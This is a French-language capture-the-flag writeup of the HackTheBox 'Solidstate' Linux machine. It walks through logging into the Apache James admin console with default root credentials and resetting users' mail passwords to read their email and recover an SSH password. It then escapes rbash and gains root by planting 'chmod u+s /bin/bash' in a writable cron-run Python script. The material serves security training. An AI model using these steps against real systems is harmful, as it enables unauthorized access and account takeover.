---
description: >-
  Solidstate HackTheBox Medium Linux machine writeup covering abusing James Remote Administration Tool, Changing a user's email password, information leakage, and Escaping Restricted Bash (rbash), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Solidstate HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/85" %}

{% hint style="warning" %}
**Skills:**

* Abusing James Remote Administration Tool
* Changing a user's email password
* Information Leakage
* Escaping Restricted Bash (rbash)
* Creating a bash script in order to detect cron jobs (procmon.sh)
* Abusing Cron Job \[Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2578).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/{3013DF16-7E79-47B4-B431-311F654C6711}.png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap.

```bash
nmap -p- --open -n -Pn -sS -vvv --min-rate 5000 10.10.10.51 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2579).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,25,80,110,119,4555)

<figure><img src="../../../.gitbook/assets/image (2580).png" alt=""><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,25,80,110,119,4555 10.10.10.51 -oN targeted 
```

<figure><img src="../../../.gitbook/assets/{4122DB1E-ED8B-4F69-A716-86C5776BAC30}.png" alt=""><figcaption></figcaption></figure>

### Port 80

#### Aucune information intéressante n'est trouvée sur le port 80.

<figure><img src="../../../.gitbook/assets/image (2581).png" alt=""><figcaption></figcaption></figure>

## JAMES Remote Administration

### Port 119 - NNTP

> Le port 119 utilise le service NNTP (Network News Transfer Protocol). Le serveur exécute une instance d'Apache James, un serveur de messagerie et de nouvelles. Nous nous connectons avec `netcat`, mais aucune information pertinente n'est trouvée.

```bash
nc 10.10.10.51 119
```

<figure><img src="../../../.gitbook/assets/image (2585).png" alt=""><figcaption></figcaption></figure>

### Port 4555 - Remote Administration Tool

> Dans le contexte de l'administration à distance, il peut être exploité pour accéder à des panneaux de contrôle ou pour interagir avec des services à distance sur la machine cible. Il est important de le scanner pour vérifier s'il est ouvert et quel service il héberge.

Nous tentons de nous connecter au panneau d'administration James via Telnet :

```bash
telnet 10.10.10.51 4555
```

<figure><img src="../../../.gitbook/assets/image (2582).png" alt=""><figcaption></figcaption></figure>

Après avoir recherché les identifiants par défaut, nous trouvons :

* **ID** : root
* **Password** : root

<figure><img src="../../../.gitbook/assets/image (2583).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2584).png" alt=""><figcaption></figcaption></figure>

Nous nous connectons avec succès et accédons au panneau d'administration de James. Nous avons la possibilité de lister les utilisateurs avec la commande `listusers`, ce qui nous permet de découvrir 5 utilisateurs :

* `user: james`
* `user: thomas`
* `user: john`
* `user: mindy`
* `user: mailadmin`

<figure><img src="../../../.gitbook/assets/image (2586).png" alt=""><figcaption></figcaption></figure>

Nous pouvons modifier les mots de passe des utilisateurs avec la commande `setpassword` pour les connecter au client de messagerie sur le port 110. Nous procédons à cette modification pour tous les utilisateurs :

```ada
setpassword james james
setpassword thomas thomas
setpassword john john
setpassword mindy mindy
setpassword mailadmin mailadmin
```

<figure><img src="../../../.gitbook/assets/image (2587).png" alt=""><figcaption></figcaption></figure>

### Port 110 - POP3

> Le port 110 est le port standard utilisé pour le protocole **POP3** (Post Office Protocol version 3). Ce protocole est utilisé par les clients de messagerie pour récupérer les emails depuis un serveur. Lorsqu'un utilisateur se connecte à un serveur POP3 via ce port, il peut télécharger ses messages.

Nous nous connectons maintenant au client POP3 via Telnet :

<pre class="language-bash"><code class="lang-bash"><strong>telnet 10.10.10.51 110
</strong></code></pre>

Pour nous connecter, nous utilisons les commandes suivantes :

```ada
USER <user>
PASS <password>
```

Nous listons les messages avec la commande `list`.

Nous observons qu'il n'y a aucun message dans les boîtes de `james` et `thomas`.

<figure><img src="../../../.gitbook/assets/image (2588).png" alt=""><figcaption></figcaption></figure>

Cependant, l'utilisateur `john` a un message que nous récupérons avec la commande `retr 1`. Le message contient le texte suivant :

> John,
>
> Pouvez-vous restreindre l'accès de Mindy jusqu'à ce qu'elle soit autorisée à rejoindre le programme ? Assurez-vous également de lui envoyer un mot de passe temporaire pour qu'elle puisse se connecter à ses comptes.
>
> Merci d'avance.
>
> Cordialement,\
> James

<figure><img src="../../../.gitbook/assets/image (2589).png" alt=""><figcaption></figcaption></figure>

Cela suggère que l'utilisateur `mindy` possède des identifiants dans sa boîte mail. En effet, nous trouvons les informations suivantes :

* **Username** : mindy
* **Password** : P@55W0rd1!2@

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2590).png" alt=""><figcaption></figcaption></figure></div>

Nous utilisons ces identifiants pour nous connecter via SSH et obtenir le flag `user.txt`.

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2591).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation :

### **Escape de Rbash vers Bash :**

L'utilisateur `mindy` utilise actuellement un shell `rbash` qui limite l'exécution de nombreuses commandes.

<figure><img src="../../../.gitbook/assets/image (2592).png" alt=""><figcaption></figcaption></figure>

Pour contourner cette restriction, nous utilisons la commande suivante lors de la connexion SSH pour obtenir un shell Bash :

```bash
ssh mindy@10.10.10.51 -t "bash --noprofile"
```

<figure><img src="../../../.gitbook/assets/image (2593).png" alt=""><figcaption></figcaption></figure>

Nous utilisons ensuite les commandes suivantes pour traiter le terminal et obtenir un shell complet :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Tâches Cron - Script Modifié (Python) :

Nous créons un script Bash pour analyser les processus en cours et détecter les tâches cron exécutées sur la machine cible :

```bash
#!/bin/bash

old_process=$(ps -eo user,command)

while true; do
	new_process=$(ps -eo user,command)
	diff <(echo "$old_process") <(echo "$new_process") | grep "[\>\<]" | grep -vE "script|command|kworker"
	old_process=$new_process
done
```

En exécutant ce script, nous remarquons que l'utilisateur **root** est en train d'exécuter un script Python situé dans le répertoire `/opt/tmp.py`.

<figure><img src="../../../.gitbook/assets/image (914).png" alt=""><figcaption></figcaption></figure>

Nous avons la possibilité de modifier ce script Python.

<figure><img src="../../../.gitbook/assets/image (915).png" alt=""><figcaption></figcaption></figure>

Nous le modifions pour ajouter la commande permettant de définir un **setuid** sur le binaire `/bin/bash`, ce qui nous permettra d'exécuter un shell Bash avec les privilèges de **root** :

```python
#!/usr/bin/env python
import os
import sys
try:
     os.system('chmod u+s /bin/bash')
except:
     sys.exit()
```

Après avoir modifié le script, nous attendons environ une minute pour que la tâche cron s'exécute.

Une fois la tâche cron exécutée, nous pouvons obtenir un shell Bash avec les privilèges **root** en exécutant la commande suivante :

```bash
/bin/bash -p
```

<figure><img src="../../../.gitbook/assets/image (916).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (917).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{1027F92C-0EA9-4241-A996-C0C29A1EA219}.png" alt="" width="531"><figcaption></figcaption></figure>
